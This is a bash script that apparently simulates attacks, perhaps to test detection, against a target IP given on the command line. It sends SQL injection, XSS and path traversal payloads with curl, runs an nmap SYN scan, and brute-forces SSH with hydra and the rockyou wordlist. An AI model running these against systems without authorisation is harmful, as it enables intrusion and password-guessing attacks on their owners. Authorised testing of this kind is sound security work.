#!/bin/bash

if [ -z "$1" ]; then
  echo "Usage: ./simulate_attacks.sh <TARGET_IP>"
  exit 1
fi

TARGET_IP="$1"

echo "[1/3] Running Apache web attack payloads against $TARGET_IP..."
curl -s -o /dev/null "http://$TARGET_IP/?id=1' OR '1'='1"
curl -s -o /dev/null "http://$TARGET_IP/?q=<script>alert(1)</script>"
curl -s -o /dev/null "http://$TARGET_IP/../../../../etc/passwd"

echo "[2/3] Running TCP SYN scan..."
sudo nmap -sS -p 22,80,443 "$TARGET_IP"

echo "[3/3] Running SSH brute-force simulation..."
hydra -l testuser -P /usr/share/wordlists/rockyou.txt -t 4 -W 1 "ssh://$TARGET_IP"
